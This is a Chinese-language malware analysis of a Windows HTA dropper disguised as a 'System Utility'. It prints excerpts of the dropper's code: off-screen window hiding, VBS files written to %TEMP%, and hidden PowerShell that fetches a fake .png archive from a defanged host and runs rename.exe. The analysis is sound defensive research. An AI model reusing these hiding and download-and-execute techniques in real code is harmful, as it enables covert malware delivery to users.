# [sample] HTA_SystemUtilityActiveXDropper_0daeaf4a（Windows 假系统工具 HTA 加载器：屏外隐身、`WScript.Shell` 落地 VBS 与 UTF-16LE Base64 PowerShell 载荷剖析）

* **攻击类型**：其他用户行为诱骗（Windows HTA 脚本投递与无窗口二阶段下载执行） · 以中性系统工具标题与 `mshta.exe` 宿主的屏外隐身窗口降低用户察觉度，绕过浏览器下载沙箱调用 `WScript.Shell` / `Scripting.FileSystemObject` 落地临时 `.vbs` 脚本，解码执行 UTF-16LE Base64 PowerShell 从伪装 `.png` 下载并运行恶意可执行文件 `rename.exe`
* **活跃时间与地区**：2025–2026 年在野捕获（MalwareBazaar 实样归档） · 未限定单一国家或地区（面向 Windows 桌面端用户） · 样本文件体积 `36,362` 字节（纯文本 HTML/HTA）；原归档档案未披露具体受害人数与涉案金额
* **涉事软件与样本**：
  * **恶意载体与伪装标识**：Windows HTA 应用程序（文件原名未在载体中固化，页面 `<title>` 与 `<HTA:APPLICATION APPLICATIONNAME>` 均设为 `"System Utility"`；内置临时脚本阵列亦包含 `"System Process"`、`"Windows Update"`、`"Runtime Broker"` 等中性系统进程名称）
  * **恶意家族与平台**：`HTA-SystemUtility` / Windows HTA（VBScript + PowerShell Dropper）
  * **落地临时文件与载荷**：在 `%TEMP%` 目录写入随机命名的 VBS 脚本（硬编码 3 个备选名：`y9Dq_qtMzohePqR.vbs`、`opvc7vKzXL.vbs`、`lDANI9Tmck5BJjTSE.vbs`，循环实际写入并运行前两项）；二阶段解压并隐藏运行 `rename.exe`
  * **C2 与远程载荷下载 URL（已去活）**：`hxxps://tools[.]bombay[.]st/3CkWAFCFpXmAiQoe1POX[.]png`（以 `.png` 图片扩展名伪装 ZIP 压缩包）
  * **调用高危接口**：`mshta.exe`、`WScript.Shell`、`Scripting.FileSystemObject`、`powershell.exe -W Hidden -EncodedCommand`、`Start-BitsTransfer`、`Net.WebClient`、`Invoke-WebRequest`、`Shell.Application`
  * **SHA-256**：`0daeaf4a0e6669dea15be284451ce0303cea3e811bba5b8b68c9747519c3ec8b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/HTA-SystemUtility_0daeaf4a0e66_0daeaf4a0e6669dea15be284451ce0303cea3e811bba5b8b68c9747519c3ec8b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/HTA-SystemUtility_0daeaf4a0e6669de.hta`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：中性“系统工具”伪装投递与 HTA 窗口屏外隐身

* **行为序列与强迫交互**：
  1. 攻击者通过邮件附件、下载页或其他社工投递渠道向 Windows 用户分发 `.hta` 恶意载体（原档案归档为系统实用程序主题加载器）。
  2. 一旦受害者双击或经外部指引触发 `mshta.exe` 加载该文件，`<HTA:APPLICATION>` 标签立即将窗体属性配置为无边框（`BORDER="none"`）、无标题栏（`CAPTION="no"`）、不在任务栏显示（`SHOWINTASKBAR="no"`）、无系统菜单（`SYSMENU="no"`）且默认最小化（`WINDOWSTATE="minimize"`）。
  3. `Window_OnLoad` 事件紧接着执行 `Window.resizeTo 0, 0` 与 `Window.moveTo - 30000, -30000`，将窗口尺寸清零并推离可视桌面区域，而页面 `<body>` 仅保留 HTML 注释 `<!-- Error 404 -->`，全程无正常交互界面供用户感知。
* **真实诱骗原话 / 界面文案**：

> **【HTA 窗口元数据与注释伪装标识】**
> * 窗口及应用标题：`"System Utility"`（“系统实用程序”）
> * 临时 VBS 内置伪装标题阵列：`"System Process"`（“系统进程”）、`"Windows Update"`（“Windows 更新”）、`"Runtime Broker"`（“运行时代理”）
> * 页面主体注释：`<!-- Error 404 -->`

#### 阶段 2：VBScript 落地双份临时 `.vbs` 脚本并静默拉起 PowerShell

* **行为序列与强迫交互**：
  1. `Window_OnLoad` 在内存中定义长度为 4 的数组 `encodedCmds(3)`，其中 `encodedCmds(0)`、`encodedCmds(1)` 与 `encodedCmds(2)` 分别填充了三段结构同源、变量名随机化的 UTF-16LE Base64 编码 PowerShell 下载指令（`encodedCmds(3)` 为空）；同时定义 `fileNames(3)` 存放预设的随机 `.vbs` 文件名（代码注释标明由服务端 PHP 动态填充：`Array of random filenames (filled by PHP)`）。
  2. 脚本创建 `Scripting.FileSystemObject` 与 `WScript.Shell` COM 对象，定位系统临时目录（`fso.GetSpecialFolder(2)`，即 `%TEMP%`），通过循环 `For i = 0 To 1` 将 `encodedCmds(0)` 与 `encodedCmds(1)` 分别写入 `%TEMP%\y9Dq_qtMzohePqR.vbs` 和 `%TEMP%\opvc7vKzXL.vbs`。
  3. 随后依次调用 `wsh.Run "wscript.exe """ & filePath & """", 0, False` 以隐藏窗口方式启动两个 `.vbs` 脚本；每个 `.vbs` 脚本内部随机抽取 `"System Process"` / `"Windows Update"` / `"Runtime Broker"` 作为名义标题后，最终调用 `sh.Run "powershell.exe -W Hidden -EncodedCommand " & encoded, 0, False`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的额外交互话术（该阶段通过双层无窗口宿主 `mshta.exe -> wscript.exe -> powershell.exe -W Hidden` 静默执行）。

#### 阶段 3：伪装 `.png` 资源拉取压缩包并自动解压运行 `rename.exe`

* **行为序列与强迫交互**：
  1. 解码后的 PowerShell 载荷首先强制启用 TLS 1.2，并在 `%TEMP%` 目录下生成无扩展名的随机文件名用于拼接 `<RandomName>.zip` 临时压缩包与同名解压目录。
  2. 为提高在不同网络与代理环境下的投递成功率，载荷按顺序尝试三种下载通道从远程服务器 `hxxps://tools[.]bombay[.]st/3CkWAFCFpXmAiQoe1POX[.]png` 拉取伪装为 PNG 图片的恶意压缩包：依次为 `Start-BitsTransfer`、`Net.WebClient.DownloadFile` 与 `Invoke-WebRequest -UseBasicParsing`。
  3. 下载完成后读取字节并自动剥离可能存在的前导 UTF-8 BOM（`0xEF 0xBB 0xBF`），校验文件头是否为 `PK` 魔数（`0x50 0x4B`）；随后依次尝试 `System.IO.Compression.ZipFile.ExtractToDirectory`、`Expand-Archive` 以及 `Shell.Application` COM 接口 `CopyHere(..., 0x14)` 解压压缩包，并轮询等待目标可执行文件 `rename.exe` 落盘（最多 120 次、每次 500 毫秒）。
  4. 确认 `rename.exe` 解压成功后，脚本切换当前工作目录至解压文件夹，调用 `Start-Process -FilePath $exePath -WindowStyle Hidden -PassThru` 在隐藏窗口中启动二阶段二进制载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（载荷拉取与启动均在 `-W Hidden` 与 `-WindowStyle Hidden` 下完成）。

#### 阶段 4：定时清理临时 VBS 痕迹并关闭 HTA 宿主

* **行为序列与强迫交互**：
  1. 主体脚本在触发双份 `.vbs` 执行后，预先注册定时器 `window.setTimeout "CleanUp", 120000, "VBScript"`。
  2. 等待 120 秒（2 分钟）后自动调用 `CleanUp()` 子例程，经 `Scripting.FileSystemObject.DeleteFile` 删除 `%TEMP%` 目录下已写入的前两个 `.vbs` 过渡文件，并执行 `window.close` 彻底退出 `mshta.exe` 宿主进程，仅留存后台运行的 `rename.exe` 进程及其解压目录。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **HTA 屏外隐藏与无任务栏属性配置**：
  * 全文 `36,362` 字节（80 行纯明文 HTML/VBScript），头部直接配置 `<HTA:APPLICATION>` 多项视觉隐藏属性并配合 `Window.moveTo - 30000, -30000` 消除任何屏幕或任务栏可见痕迹：
```html
<title>System Utility</title>
<HTA:APPLICATION ID="Dynamic" APPLICATIONNAME="System Utility" BORDER="none" CAPTION="no" SHOWINTASKBAR="no"
    WINDOWSTATE="minimize" SYSMENU="no" />
<script language="VBScript">
    Sub Window_OnLoad
    ' Hide the window completely
    Window.resizeTo 0, 0
    Window.moveTo - 30000, -30000
```
* **服务端 PHP 生成痕迹与双路冗余 VBS 启动结构**：
  * 脚本内保留服务端生成器注释 `' Array of random filenames (filled by PHP)` 与三组高度同构的 UTF-16LE Base64 `encodedCmds(0..2)`，循环落地临时 `.vbs` 后以 `window.setTimeout "CleanUp", 120000, "VBScript"` 延迟 2 分钟自清理：
```vbscript
' Array of random filenames (filled by PHP)
    Dim fileNames(3)
fileNames(0) = "y9Dq_qtMzohePqR.vbs"
fileNames(1) = "opvc7vKzXL.vbs"
fileNames(2) = "lDANI9Tmck5BJjTSE.vbs"
...
For i = 0 To 1
    filePath = tempFolder & "\" & fileNames(i)
    ...
    Set file = fso.CreateTextFile(filePath, True)
    file.Write vbsContent
    file.Close
    wsh.Run "wscript.exe """ & filePath & """", 0, False
Next
window.setTimeout "CleanUp", 120000, "VBScript"
```
* **PowerShell 二阶段下载链与伪装 PNG 剥头特征**：
  * 解码 `encodedCmds(0..2)` 可见每段均以随机混淆变量名封装完全一致的逻辑：从 `hxxps://tools[.]bombay[.]st/3CkWAFCFpXmAiQoe1POX[.]png` 下载、剥除可选 UTF-8 BOM 并验证 `0x50 0x4B`（`PK`）ZIP 头、三路解压后隐藏运行 `rename.exe`：
```powershell
$KOokXMv35VQIs = "hxxps://tools[.]bombay[.]st/3CkWAFCFpXmAiQoe1POX[.]png"
...
$m05MVNDicjgRhVV5yeSh = "rename.exe"
# 依次尝试 Start-BitsTransfer / Net.WebClient / Invoke-WebRequest 下载至 %TEMP%\<Random>.zip
# 若存在 0xEF 0xBB 0xBF 前导 BOM 则裁剪后校验 PK (0x50 0x4B) 头
# 依次尝试 ZipFile::ExtractToDirectory / Expand-Archive / Shell.Application CopyHere 解压
$dqztExMnLO3W = Start-Process -FilePath $exePath -WindowStyle Hidden -PassThru
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘 HTA 实样字节与解码载荷的静态逆向分析整理）。
* **真实下载样本**：
  * **来源池**：`MalwareBazaar_Live`（本地长期持久化实样，首次捕获标注 `2025-2026`）
  * **SHA-256**：`0daeaf4a0e6669dea15be284451ce0303cea3e811bba5b8b68c9747519c3ec8b`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/HTA-SystemUtility_0daeaf4a0e66_0daeaf4a0e6669dea15be284451ce0303cea3e811bba5b8b68c9747519c3ec8b.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/HTA-SystemUtility_0daeaf4a0e6669de.hta`
  * **关联本地历史归档路径**：`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\0daeaf4a0e6669de\0daeaf4a0e6669dea15be284451ce0303cea3e811bba5b8b68c9747519c3ec8b.hta`；`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\0daeaf4a0e6669dea15be284451ce0303cea3e811bba5b8b68c9747519c3ec8b.zip`（归档解压密码 `infected`）
